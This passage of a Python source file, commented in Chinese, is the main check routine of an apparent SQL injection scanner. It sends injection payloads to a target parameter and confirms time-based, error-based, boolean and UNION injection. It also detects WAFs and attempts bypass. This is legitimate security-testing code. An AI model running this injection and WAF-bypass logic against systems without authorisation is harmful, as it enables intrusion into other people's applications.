            )
            t0 = time.time()
            _r_nosleep2 = await async_get(
                url_no_sleep, session=session,
                timeout=_converge_timeout(10, _budget_remaining(deadline)),
                no_retry=True,
            )
            control.append(10.0 if is_timeout_result(_r_nosleep2) else time.time() - t0)

            diff = mean_of(treatment) - mean_of(control)

            # 旧语义兜底①：注入请求超时（延迟≥timeout）而对照组正常 → 强信号
            if any(t >= sleep_seconds + 3 for t in treatment) and \
                    control and mean_of(control) < max(2.0, sleep_seconds * 0.5):
                return True, diff

            sig, t_val = welch_significant(treatment, control)
            # 实用差值用**绝对下限**：不能用 sleep_seconds 折算 ——
            # sleep_seconds 是调用方传的"期望注入时长"（默认 5s），而 payload
            # 实际生效时长由目标决定（实测靶机是 2s 门限），按它折算会漏报。
            if sig and diff >= 1.5:
                return True, diff
            # 旧语义兜底②：统计不可判定（t=0，如两组无差异/样本异常）→ 退回旧判据
            if t_val == 0.0 and diff > threshold:
                return True, diff
            return False, diff

        except Exception as e:  # noqa: BLE001
            logger.debug(f"时间盲注验证异常: {e}")
            return False, 0.0

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-20 修（Bundle 子超时丢结果）：编排层（phases_executor._execute_engine_check）
        # 会给每个引擎套 engine_task_timeout_s（默认 90s）的 wait_for，超时即 return None
        # ⇒ 该引擎本轮**已确认的 finding 全部被丢弃**。SQLi 的请求计划结构上必然 >90s
        # （负向最坏 ~135s / 正向最坏 ~405s），所以历史上 25 次调用里 18 次跑满 90s 被砍。
        # 改法：编排层把墙钟 deadline 灌进 kwargs，本引擎按阶段自己提前收口，
        # 返回**已确认**的 finding，而不是被外层整轮 wait_for 砍掉。
        # 2026-10-21：统一走模块级预算口径（见文件头注释）。
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        # 2026-10-21：入口预算门 —— deadline 已过（或预算低到跑不出任何确认点）
        # 就立刻返回，**不发任何请求**（此时还没有任何已确认结论，
        # 外层 wait_for 砍掉也不损失结果）。
        if _budget_left() < _BUDGET_MIN_VIABLE_S:
            self.log_debug(
                f"预算不足（剩 {_budget_left():.2f}s），直接跳过 SQLi 检测"
            )
            return None

        response_text = normal_resp[1] if isinstance(normal_resp, tuple) and len(normal_resp) > 1 else ""
        target_lower = f"{url} {param} {response_text}".lower()
        if any(item in target_lower for item in self.SQL_PARAM_BLACKLIST):
            self.log_debug(f"参数/响应包含监控特征，跳过 SQLi 检测: {param}")
            return None

        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(
                    url, session=session,
                    timeout=_converge_timeout(5, _budget_left()),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        _normal_status, _normal_text = normal_resp[0], normal_resp[1] if normal_resp[1] else ""

        # 2026-10-21：参数探针 / DB 指纹属**前期成本**阶段（本身不产生判定结论）——
        # 预算不足时直接跳过进 payload 主循环：probe_param 恒 True（fail-open），
        # 指纹失败只降级为 "All"（payload 集合更大，判据不变）。
        db_type, db_identified = "All", False
        if _budget_left() < _BUDGET_RESERVE_S:
            self.log_debug(
                f"预算不足（剩 {_budget_left():.1f}s），跳过参数探针与数据库指纹，"
                f"直接进 payload 主循环"
            )
        else:
            if not await self.probe_param(url, param, parsed_query, session):
                self.log_debug(f"参数 {param} 无响应特征，跳过")
                return None

            db_type, db_identified = await self._fingerprint_db(
                url, param, parsed_query, session, deadline=_deadline
            )
            if not db_identified:
                logger.debug(f"[{self.name}] 数据库类型未知，使用全部 Payload")
                db_type = "All"

        payloads = self._get_payloads_for_db(db_type, param, kwargs.get('max_payloads', self.max_payloads))

        if kwargs.get('enable_obfuscation', self.enable_obfuscation):
            payloads = self.obfuscate_payloads(payloads, level=1)

        # 优化3: 快失败 —— 先用少量探针判断该参数是否值得全量 payload 检测。
        # 安全约束：探针必须覆盖 error-based + boolean-based + time-based 三类特征，
        # 任一命中（响应差异 / SQL 报错 / 明显延时）都继续全量检测，避免漏掉盲注。
        # 2026-10-21：预算不足时不跑快失败探针门（探针本身不产生结论，
        # 只是"要不要进全量"的优化）⇒ 直接进主 payload 循环，省掉 3 发探针。
        _run_fast_fail = (
            settings.sqli_fast_fail
            and len(payloads) > 5
            and _budget_left() >= _BUDGET_RESERVE_S
        )
        if _run_fast_fail:
            # 2026-11-08 修（D1）：探针选取抽到模块级 select_fast_fail_probes()，
            # 缺陷与实测数据见该函数上方注释；此处只保留调用点。
            probes = select_fast_fail_probes(payloads, db_type)
            _any_signal = False
            _probe_budget_out = False
            for _probe_payload, _probe_desc in probes:
                # 2026-10-20：探针单发只要 10/20s，但 3 个探针叠上前面的 fingerprint
                # 就可能吃掉整轮预算。没有预算则**不再新增请求**，等价于"该探针无信号"，
                # 落到下方既有的 `if not _any_signal: return None` 路径（判据不变）。
                if _budget_left() <= 0:
                    # 2026-10-21：探针阶段预算耗尽 ⇒ **不**按"无信号"直接 return None
                    # （那会白丢主循环本可确认的 finding）⇒ 跳出探针循环，
                    # 继续走主 payload 循环（那里有确认点）。
                    self.log_debug(f"探针阶段预算耗尽（{param}），跳出探针阶段继续主 payload 循环")
                    _probe_budget_out = True
                    break
                _is_time_probe = any(
                    k in str(_probe_payload).upper()
                    for k in ('SLEEP', 'PG_SLEEP', 'WAITFOR', 'DBMS_LOCK')
                )
                try:
                    _probe_url = build_attack_url(url, param, _probe_payload, parsed_query)
                    _probe_start = time.time()
                    _probe_resp = await async_get(
                        _probe_url,
                        session=session,
                        timeout=_converge_timeout(20 if _is_time_probe else 10, _budget_left()),
                        no_retry=True,
                    )
                    _probe_elapsed = time.time() - _probe_start
                    if not (isinstance(_probe_resp, tuple) and len(_probe_resp) >= 2):
                        continue
                    _p_status, _p_text = _probe_resp[0], _probe_resp[1] or ""
                    # 不稳定响应不作为信号，也不作为否定依据
                    if _p_status in (0, 429) or _p_status >= 500:
                        # 例外①：含 SQL 报错特征（error-based 注入常以 500 返回 DB 错误）
                        # 应视为命中信号；否则报错注入在探针阶段就被快失败，永远漏检。
                        if self._has_sql_error(_p_text):
                            _any_signal = True
                            break
                        # 例外②（时间盲注漏检的最后一环）：**时间型探针超时** —— 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md。超时是**返回 status=0** 而非抛异常 ⇒ 若在此直接 continue，下方 `_is_time_probe and _probe_elapsed >= 1.5` 永远评估不到该探针 ⇒ 快失败 return None ⇒ 全量检测永不执行。超时本身就是"延迟≥阈值"的最强信号。
                        if _is_time_probe and _probe_elapsed >= 1.5:
                            _any_signal = True
                            break
                        continue
                    if self._has_sql_error(_p_text):
                        _any_signal = True
                        break
                    if _is_time_probe and _probe_elapsed >= 1.5:
                        _any_signal = True  # 疑似时间盲注，继续全量检测
                        break
                    # 短响应差异天然被压缩（如 "1 row: id=1" vs "2 rows returned"
                    # diff≈0.13），用更低阈值避免漏判布尔/报错注入的快失败信号
                    # （否则快失败误判“无差异”直接 return None，全量检测永不执行 → SQLi 漏检）。
                    _fast_thr = 0.1 if (len(_normal_text) < 50 or len(_p_text) < 50) else 0.15
                    _has_diff, _diff = self.has_response_diff(
                        normal_resp,
                        (_p_status, self.strip_payload_reflection(_p_text, _probe_payload), {}),
                        threshold=_fast_thr,
                    )
                    if _has_diff:
                        _any_signal = True
                        break
                except Exception:  # noqa: BLE001
                    continue

            # 2026-10-21：探针阶段**未跑完**（预算耗尽）时不能按"无信号"收口 ——
            # 判据不变的前提是"探针确实跑完且都无差异"⇒ 预算中断时继续主 payload 循环。
            if not _any_signal and not _probe_budget_out:
                self.log_debug(
                    f"参数 {param} 快失败：{len(probes)} 个探针（含布尔/时间盲注）"
                    f"均无差异，跳过 SQLi 全量检测（{len(payloads)} payloads）"
                )
                return None

        compliant = kwargs.get('compliant', False)

        # 2026-10-21：已确认的 finding 存局部变量，break 后统一 return
        # （预算耗尽时不再整份丢弃 —— 这正是本次修复的核心收益）。
        _confirmed: Optional[Dict] = None

        # 2026-11-09：WAF 阻断按 payload 族跟踪（同族被拦只放弃该族），
        # 避免"只拦 OR 族"的 WAF 顺手丢掉 AND/quote/time 族的真洞。
        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            # 2026-10-20：分阶段收口的**主收益点**。_get_payloads_for_db 把 param 相关
            # payload 前置，且布尔/报错类天然排在时间盲注类之前 ⇒ 预算耗尽时 break，
            # 前面已判定的 finding 会正常 return，不被外层 wait_for 整轮砍掉。
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(1.0 / max(1, settings.rps))

            is_time_based = any(kw in payload.upper() for kw in ['SLEEP', 'PG_SLEEP', 'WAITFOR', 'DBMS_LOCK'])
            # 2026-10-21：请求超时按剩余预算收敛（核心修复）。
            _base_timeout = 20 if is_time_based else settings.timeout
            timeout = _converge_timeout(_base_timeout, _budget_left())
            # 超时若是被**预算截断**（timeout < base），那就不是「目标被 SLEEP 挂住」
            # 的证据（本来要睡 5s，被我们主动砍短）⇒ 不能据此报时间盲注。
            # 截断得**不狠**（≥ base 的一半，如 20s→12s）时语义仍成立：目标本来
            # 要睡 5s，12s 超时照样说明它被挂住了 ⇒ 保留原判定。
            _timeout_truncated = timeout < (_base_timeout / 2.0)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                start_time = time.time()
                # 见 docs/records/incidents/2026-09-19-n2-5xx-retry-sqli-miss.md —— 5xx 是报错注入的**判定信号**而非瞬时故障；此前 no_retry 仅对时间型生效 ⇒ 每个报错 payload 被重试 3 轮、SQLi 全量检测累计 113s，撞上编排层 wait_for(120) 被杀后静默 return None。故注入请求一律不重试（另一半修复在 `core/scanner.py` 的 safe_request）。
                resp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                elapsed = time.time() - start_time

                if isinstance(resp, tuple) and len(resp) >= 2:
                    attack_status, attack_text = resp[0], resp[1] if resp[1] else ""
                else:
                    attack_status = 0
                    attack_text = ""

                # 见 docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— async_get 超时是**返回 status=0** 而非抛异常 ⇒ 原 `except asyncio.TimeoutError` 恒不可达；「状态码 0 就跳过」只在响应含 SQL 报错特征时才放行 ⇒ 时间盲注的最强信号（请求被 SLEEP 挂住）被当"响应不稳定"丢弃 ⇒ 目标挂死时静默漏检。故必须在跳过之前显式判定。
                if is_timeout_result(resp):
                    if is_time_based and not _timeout_truncated:
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-时间盲注({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'请求超时 ({timeout}s)，可能触发 SLEEP',
                            'diff_ratio': 0.5,
                            'time_based': True,
                            'timeout': True,
                            'db_type': db_type,
                            'method': 'time_based'
                        }
                        break
                    if is_time_based and _timeout_truncated:
                        # 超时是我们自己按预算砍短造成的（本来要睡 5s，被截到 <5s）
                        # ⇒ 不是「目标被 SLEEP 挂住」的证据 ⇒ 不报时间盲注（避免误报）。
                        self.log_debug(
                            f"请求超时但超时被预算截断（{timeout}s < {_base_timeout}s），"
                            f"按预算截断处理，不判时间盲注"
                        )
                    self.log_debug(f"请求超时: {attack_url}")

                # 准确率修复：服务器错误/限流/连接失败（5xx/429/0）与 payload 无关，
                # 差异来自错误页 → 跳过该 payload（不稳定目标会随机返回 502）。
                # 例外：响应已含 SQL 报错特征（error-based 注入常以 500 返回 DB 错误），
                # 不能当作不稳定跳过，必须落到下方报错注入判定（否则报错注入永远漏检）。
                if attack_status in (0, 429) or attack_status >= 500:
                    if self._has_sql_error(attack_text):
                        pass  # 含 SQL 报错特征 → 继续走下方报错注入判定
                    else:
                        self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                        # P1-15b：目标持续不可达/限流（含反制封禁判定为 status 0）
                        # → 继续全量检测只会空转放大请求量，达到阈值即停。
                        if self._note_unstable_block(url, param) >= _UNSTABLE_BAIL:
                            self.log_debug("目标持续不稳定，停止该参数后续 SQLi 检测")
                            break
                        continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    # 2026-11-09：族级 bail —— 同族被拦达阈值只放弃该族；多族被拦才放弃参数。
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                matched_phrases = self._matched_sql_error_phrases(attack_text)
                if matched_phrases:
                    # 基线对比（与 UNION 路径对齐）：报错短语若已存在于正常响应
                    # （静态页面提及 SQL/数据库等）或来自被回显的 payload 本身，
                    # 不算注入触发 → 跳过，避免把靶场首页等静态内容误判成报错注入。
                    _norm_lower = (_normal_text or '').lower()
                    _payload_lower = payload.lower()
                    new_phrases = [
                        p for p in matched_phrases
                        if p not in _norm_lower and p not in _payload_lower
                    ]
                    if new_phrases:
                        evidence = self._extract_sql_error(attack_text)
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-报错注入({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'SQL错误特征(新出现): {evidence}',
                            'diff_ratio': 0.5,
                            'elapsed': elapsed,
                            'db_type': db_type,
                            'method': 'error_based',
                            'sql_error_phrases': new_phrases
                        }
                        break
                    self.log_debug(
                        f"参数 {param} 响应含 SQL 报错关键词但基线已存在，"
                        f"判定为静态噪声，跳过报错注入"
                    )
                    continue

                if is_time_based and elapsed >= 2.0:
                    reverse_payload = self._generate_reverse_payload(payload)
                    # 逆命题仍含 sleep 关键字（SLEEP(0) 在部分靶场仍触发延时）→ 合成恒真对照
                    if reverse_payload and 'sleep' in reverse_payload.lower():
                        _synth = re.sub(r'SLEEP\(\d+\)', '1=1', reverse_payload, flags=re.I)
                        if _synth != reverse_payload:
                            reverse_payload = _synth
                    if reverse_payload and reverse_payload != payload:
                        is_real_time_based, diff = await self._verify_time_based(
                            url, param, payload, reverse_payload, parsed_query, session,
                            deadline=_deadline,
                        )
                        if is_real_time_based:
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'SQL注入-时间盲注({desc})',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': f'确认延迟 {diff:.1f}s (对比请求正常)',
                                'diff_ratio': 0.5,
                                'time_based': True,
                                'elapsed': elapsed,
                                'db_type': db_type,
                                'method': 'time_based'
                            }
                            break
                    elif elapsed > 8.0:
                        # ⑧ 三层漏斗：单次大延时未过第二层（A/B逆命题延时复核），
                        #     不满足第三层"AND返回空或超时"的可复现确认 → 疑似不进报告
                        self.log_debug(
                            f"参数 {param} 单次响应延迟 {elapsed:.1f}s 但无 A/B 延时复核，"
                            f"按⑧策略跳过疑似时间盲注"
                        )
                        continue

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.15
                )

                if has_diff:
                    reverse_payload = self._generate_reverse_payload(payload)
                    if reverse_payload and reverse_payload != payload:
                        # ab_verify 走 safe_request（超时固定 settings.timeout，在模块外）⇒
                        # 预算不足时不进这一步，直接收口（避免挂在不可控的长请求上）。
                        if _budget_left() < _BUDGET_RESERVE_S:
                            self.log_debug(
                                f"预算不足（剩 {_budget_left():.1f}s），跳过 A/B 复核并收口"
                            )
                            break
                        try:
                            # 2026-10-21：ab_verify 内部用 safe_request（超时固定 settings.timeout），
                            # 不可控 ⇒ 用剩余预算给它套一层 wait_for，避免挂在 30s 长请求上。
                            ab_result = await asyncio.wait_for(
                                self.ab_verify(
                                    url, param, payload, reverse_payload,
                                    parsed_query, session, normal_resp
                                ),
                                timeout=max(1.0, _budget_left()),
                            )
                        except Exception:  # noqa: BLE001  # 2026-10-26：原全角括号写法非法，ruff 告警且不生效（体检报告 P1）
                            self.log_debug("A/B 复核未在预算内完成，按未验证处理")
                            ab_result = {'verified': False, 'diff_ratio': 0.0}
                        if not ab_result.get('verified', False):
                            # 线2.1：无特征布尔对 A/B 常只差一个数字（"2 rows" vs "0 rows"），
                            # 字符级 difflib 阈值(0.15)不敏感 → 补充数字骨架检测。
                            # 用 async_get 绕过 safe_request 缓存取逆命题新鲜响应；
                            # 对比前剥离双方 payload 反射，防止回显型目标误判。
                            try:
                                _rev_url = build_attack_url(url, param, reverse_payload, parsed_query)
                                _rr = await async_get(_rev_url, session=session, timeout=timeout, no_retry=True)
                                if (isinstance(_rr, tuple) and len(_rr) >= 2
                                        and _rr[0] not in (0, 429) and _rr[0] < 500
                                        and self._digits_only_diff(
                                            self.strip_payload_reflection(attack_text, payload),
                                            self.strip_payload_reflection(_rr[1] or "", reverse_payload),
                                        )):
                                    ab_result = {'verified': True, 'diff_ratio': 0.3,
                                                 'evidence': 'A/B 仅数字令牌差异'}
                                    self.log_debug(
                                        f"参数 {param} A/B 数字骨架一致且数字令牌不同，"
                                        f"判定无特征布尔差异成立"
                                    )
                            except Exception:  # noqa: BLE001
                                logger.debug("suppressed exception (engine audit)")
                        if ab_result.get('verified', False):
                            # 准确率修复（纯回显/echo 接口）：这类接口把任意输入原样返回，
                            # 使 A/B 差异（含数字骨架差异）与反射验证双双通过，把“输入被
                            # 回显”误判为 SQL 布尔盲注。若无害对照值也产生同量级响应差异，
                            # 说明差异与 SQL 语义无关（仅参数值被回显），按 fail-closed 不报；
                            # 真注入仍由 error-based / time-based 及声明侧 sql_error 覆盖。
                            # 2026-11-08 修（数值参数漏报本族首因）：良性对照必须**本身有效**。
                            # 实测 ReadNews.aspx?id=1：`?id=1zq7benign`（非数值打进数值参数）
                            # 让后端 SQL 报错被吞 ⇒ 响应体长 0 ⇒ 与基线 diff≈0.83 ⇒ 本段
                            # 判「良性值也产生差异 ⇒ 纯回显噪声」⇒ return None，把**A/B 已
                            # 通过**的真布尔盲注当场否决。即：破掉的对照被当成了证据。
                            # 现改为：对照响应为 0/429/5xx/空体 ⇒ 该对照无效，不得据此否决。
                            _benign = '1zq7benign'
                            try:
                                _bu = build_attack_url(url, param, _benign, parsed_query)
                                _br = await async_get(_bu, session=session, timeout=timeout, no_retry=True)
                                if isinstance(_br, tuple) and len(_br) >= 2:
                                    _b_status, _b_text = _br[0], (_br[1] or "")
                                    if _b_status in (0, 429) or _b_status >= 500 \
                                            or not _b_text.strip():
                                        self.log_debug(
                                            f"参数 {param} 良性对照响应无效（HTTP {_b_status}，"
                                            f"体长 {len(_b_text)}）⇒ 该对照不构成证据，"
                                            f"不据此否决 A/B 已通过的布尔差异"
                                        )
                                    else:
                                        _bhas, _bdiff = self.has_response_diff(
                                            normal_resp,
                                            (_b_status, self.strip_payload_reflection(_b_text, _benign), {}),
                                            threshold=0.15,
                                        )
                                        if _bhas and _bdiff >= 0.15:
                                            self.log_debug(
                                                f"参数 {param} 良性对照亦产生响应差异，"
                                                f"判定纯回显噪声，按 fail-closed 不报布尔盲注"
                                            )
                                            return None
                            except Exception:  # noqa: BLE001
                                logger.debug("suppressed exception (engine audit)")
                            # ⑧ 第二层补充：A/B逆命题通过后，重放攻击请求做稳定性复核，
                            #    防止一次性抖动通过A/B（SPA/CDN随机差异）
                            try:
                                rresp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                            except Exception:  # noqa: BLE001
                                rresp = None
                            if isinstance(rresp, tuple) and len(rresp) >= 2:
                                r_status, r_text = rresp[0], rresp[1] or ""
                                if r_status in (0, 429) or r_status >= 500:
                                    self.log_debug(
                                        f"参数 {param} 重放响应不稳定 (HTTP {r_status})，按⑧跳过"
                                    )
                                    continue
                                r_has, r_diff = self.has_response_diff(
                                    normal_resp,
                                    (r_status, self.strip_payload_reflection(r_text, payload), {}),
                                    threshold=0.15
                                )
                                if not r_has or r_diff < 0.15:
                                    self.log_debug(
                                        f"参数 {param} A/B通过但重放差异消失 ({r_diff:.1%})，"
                                        f"判定为响应抖动，按⑧跳过"
                                    )
                                    continue
                            # 线2.1 数字骨架 A/B 已实证（骨架一致 + 数字令牌集不同，且已剥离
                            #    payload 反射对比）：盲注差异由 A/B 本身证明，SPA/回显噪声已被
                            #    "骨架一致"约束排除，反射验证门在此不再适用（否则 WAF 过滤下
                            #    不回显的纯布尔盲注靶场被降级→C10 误杀）。直接报确认布尔盲注。
                            if ab_result.get('evidence') == 'A/B 仅数字令牌差异':
                                _confirmed = {
                                    'url': url,
                                    'parameter': param,
                                    'payload': payload,
                                    'type': 'SQL注入-布尔盲注(数字骨架A/B)',
                                    'severity': 'High',
                                    'engine_confidence': '高',
                                    'confidence': 'high',
                                    'evidence': 'A/B 数字骨架一致且数字令牌集不同（剥离 payload 反射后有差异），'
                                                '判定无特征布尔差异成立',
                                    'diff_ratio': 0.3,
                                    'elapsed': elapsed,
                                    'db_type': db_type,
                                    'method': 'boolean_based',
                                    'ab_verified': True,
                                    'reflection_verified': False,
                                    'digit_skeleton_verified': True,
                                }
                                break
                            # 2026-11-08 新增（见 _boolean_reverse_baseline_signature 文档串）：
                            # 数值布尔盲注的真实形态常是「真命题整段变长 / 逆命题回到基线」
                            # （实测 22936B vs 13528B vs 基线 13255B），数字骨架判据必然失效、
                            # 盲注又无回显 ⇒ 只能报 Medium 疑似。此处补上语义判据后即可确认。
                            _rev_text = ''
                            if reverse_payload and _budget_left() >= _BUDGET_RESERVE_S:
                                try:
                                    _rvu = build_attack_url(url, param, reverse_payload, parsed_query)
                                    _rv = await async_get(_rvu, session=session, timeout=timeout, no_retry=True)
                                    if (isinstance(_rv, tuple) and len(_rv) >= 2
                                            and _rv[0] not in (0, 429) and _rv[0] < 500):
                                        _rev_text = _rv[1] or ''
                                except Exception:  # noqa: BLE001
                                    _rev_text = ''
                            if _rev_text:
                                _sig_ok, _sig_why, _a_d, _r_d = self._boolean_reverse_baseline_signature(
                                    normal_resp, attack_text, _rev_text, payload, reverse_payload
                                )
                                if _sig_ok:
                                    self.log_debug(
                                        f'参数 {param} 布尔语义签名成立：{_sig_why}'
                                    )
                                    _confirmed = {
                                        'url': url,
                                        'parameter': param,
                                        'payload': payload,
                                        'type': f'SQL注入-布尔盲注({desc})',
                                        'severity': 'High' if _a_d > 0.5 else 'Medium',
                                        'engine_confidence': '高' if _a_d > 0.5 else '中',
                                        'confidence': 'high' if _a_d > 0.5 else 'medium',
                                        'evidence': f'{_sig_why}（逆命题 {reverse_payload}）',
                                        'diff_ratio': _a_d,
                                        'reverse_diff_ratio': _r_d,
                                        'elapsed': elapsed,
                                        'db_type': db_type,
                                        'method': 'boolean_based',
                                        'ab_verified': True,
                                        'reverse_baseline_verified': True,
                                        'reflection_verified': False,
                                    }
                                    break
                                self.log_debug(
                                    f'参数 {param} 布尔语义签名不成立：{_sig_why}'
                                )
                            # ⑥ 反射证据验证：注入唯一12位token，剥离基线后确认反射，
                            #    有反射才可报 High；无反射一律降级（抗SPA噪声/参数化误报）
                            if _budget_left() <= 0:
                                self.log_debug(
                                    f"预算耗尽（剩 {_budget_left():.1f}s），跳过反射验证并收口"
                                )
                                break
                            try:
                                # 2026-10-21：反射验证器内部超时固定 25s，不可控 ⇒ 套 wait_for。
                                reflected, reflect_evidence = await asyncio.wait_for(
                                    self.reflective_validator.validate_reflection(
                                        url, param, payload, parsed_query, session,
                                        baseline_resp=normal_resp
                                    ),
                                    timeout=max(1.0, _budget_left()),
                                )
                            except Exception:  # noqa: BLE001  # 2026-10-26：原全角括号写法非法，ruff 告警且不生效（体检报告 P1）
                                self.log_debug("反射验证未在预算内完成，按无反射处理")
                                reflected, reflect_evidence = False, ""
                            if reflected:
                                _confirmed = {
                                    'url': url,
                                    'parameter': param,
                                    'payload': payload,
                                    'type': f'SQL注入-布尔盲注({desc})',
                                    'severity': 'High' if diff_ratio > 0.3 else 'Medium',
                                    'engine_confidence': '高' if diff_ratio > 0.3 else '中',
                                    'confidence': 'high' if diff_ratio > 0.3 else 'medium',
                                    'evidence': f'响应差异 {diff_ratio:.1%}, A/B验证通过, {reflect_evidence}',
                                    'diff_ratio': diff_ratio,
                                    'elapsed': elapsed,
                                    'db_type': db_type,
                                    'method': 'boolean_based',
                                    'ab_verified': True,
                                    'reflection_verified': True
                                }
                                break
                            self.log_debug(
                                f"参数 {param} A/B 差异稳定但无 token 反射，"
                                f"疑似 SPA/参数化噪声，布尔盲注降级为疑似"
                            )
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'SQL注入-布尔盲注疑似({desc})',
                                'severity': 'Medium',
                                'engine_confidence': '中',
                                'confidence': 'low',
                                'evidence': f'响应差异 {diff_ratio:.1%}, A/B验证通过但无唯一token反射',
                                'diff_ratio': diff_ratio,
                                'elapsed': elapsed,
                                'db_type': db_type,
                                'method': 'boolean_based_suspect',
                                'ab_verified': True,
                                'reflection_verified': False
                            }
                            break
                    elif diff_ratio > 0.3:
                        # 准确率修复：无法构造逆命题做 A/B 验证时的双重噪声对照
                        # 1) 良性对照：无害但不同的参数值若也产生相近差异
                        #    （参数回显/错误页/参数化行为），判定为噪声 → 跳过
                        benign_probe = '1zq7benign'
                        benign_url = build_attack_url(url, param, benign_probe, parsed_query)
                        benign_diff = 0.0
                        try:
                            bresp = await async_get(
                                benign_url, session=session,
                                timeout=_converge_timeout(settings.timeout, _budget_left()),
                                no_retry=True
                            )
                            # 2026-11-08：无效对照（0/429/5xx/空体）不构成证据，见上方同名注释。
                            # 否则「非数值打进数值参数 ⇒ 后端报错被吞 ⇒ 空响应」会把
                            # benign_diff 撑到 0.8+，反向否决真实差异。
                            if isinstance(bresp, tuple) and len(bresp) >= 2 \
                                    and bresp[0] not in (0, 429) and bresp[0] < 500 \
                                    and (bresp[1] or "").strip():
                                _, benign_diff = self.has_response_diff(
                                    normal_resp,
                                    (bresp[0], self.strip_payload_reflection(bresp[1] or "", benign_probe), {}),
                                    threshold=0.15
                                )
                        except Exception:  # noqa: BLE001
                            benign_diff = 0.0
                        if benign_diff >= diff_ratio * 0.6:
                            self.log_debug(
                                f"参数 {param} 对良性值也有 {benign_diff:.1%} 差异，"
                                f"判定为参数化噪声，跳过疑似布尔盲注"
                            )
                            continue
                        # 2) 稳定性复查：重放同一攻击请求，若差异消失
                        #    （响应内容易变/单次抖动），判定为不稳定 → 跳过
                        try:
                            rresp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                        except Exception:  # noqa: BLE001
                            rresp = None
                        if isinstance(rresp, tuple) and len(rresp) >= 2:
                            r_has, r_diff = self.has_response_diff(
                                normal_resp,
                                (rresp[0], self.strip_payload_reflection(rresp[1] or "", payload), {}),
                                threshold=0.15
                            )
                            if not r_has or r_diff < 0.15:
                                self.log_debug(
                                    f"参数 {param} 重放后差异消失 ({r_diff:.1%})，"
                                    f"判定为响应抖动，跳过疑似布尔盲注"
                                )
                                continue
                        # ⑧ 参数级三层漏斗：疑似层（仅响应差异，无A/B逆命题行为确认）不进报告
                        # ① 布尔/时间探针 → suspect
                        # ② A/B逆命题 + 稳定性复核 → probable
                        # ③ 真实注入确认（OR正常/AND空或超时/UNION回显/报错/反射token 五选二）→ confirmed
                        # 仅第三层进报告：疑似层一律跳过，杜绝假404与抖动噪声
                        self.log_debug(
                            f"参数 {param} 响应差异 {diff_ratio:.1%} 但未过三层漏斗第二层"
                            f"（无A/B逆命题+稳定性复核），按⑧策略跳过疑似布尔盲注"
                        )
                        continue

                if 'UNION' in payload.upper() and attack_status == 200:
                    # 准确率修复：
                    # 1. 去掉泛化词 'version'（httpbin 主页的 /version 端点链接曾触发误报）；
                    # 2. 基线对比：数据库关键词若在正常响应中已存在，不算注入回显；
                    # 3. 回显排除：关键词若来自被回显的 payload 本身，不算。
                    _db_kws = ['mysql', 'mariadb', 'postgresql', 'oracle', 'sqlite', 'mssql']
                    _attack_lower = attack_text.lower()
                    _normal_lower = (_normal_text or '').lower()
                    _payload_lower = payload.lower()
                    _db_hit = any(
                        kw in _attack_lower
                        and kw not in _normal_lower
                        and kw not in _payload_lower
                        for kw in _db_kws
                    )
                    if _db_hit:
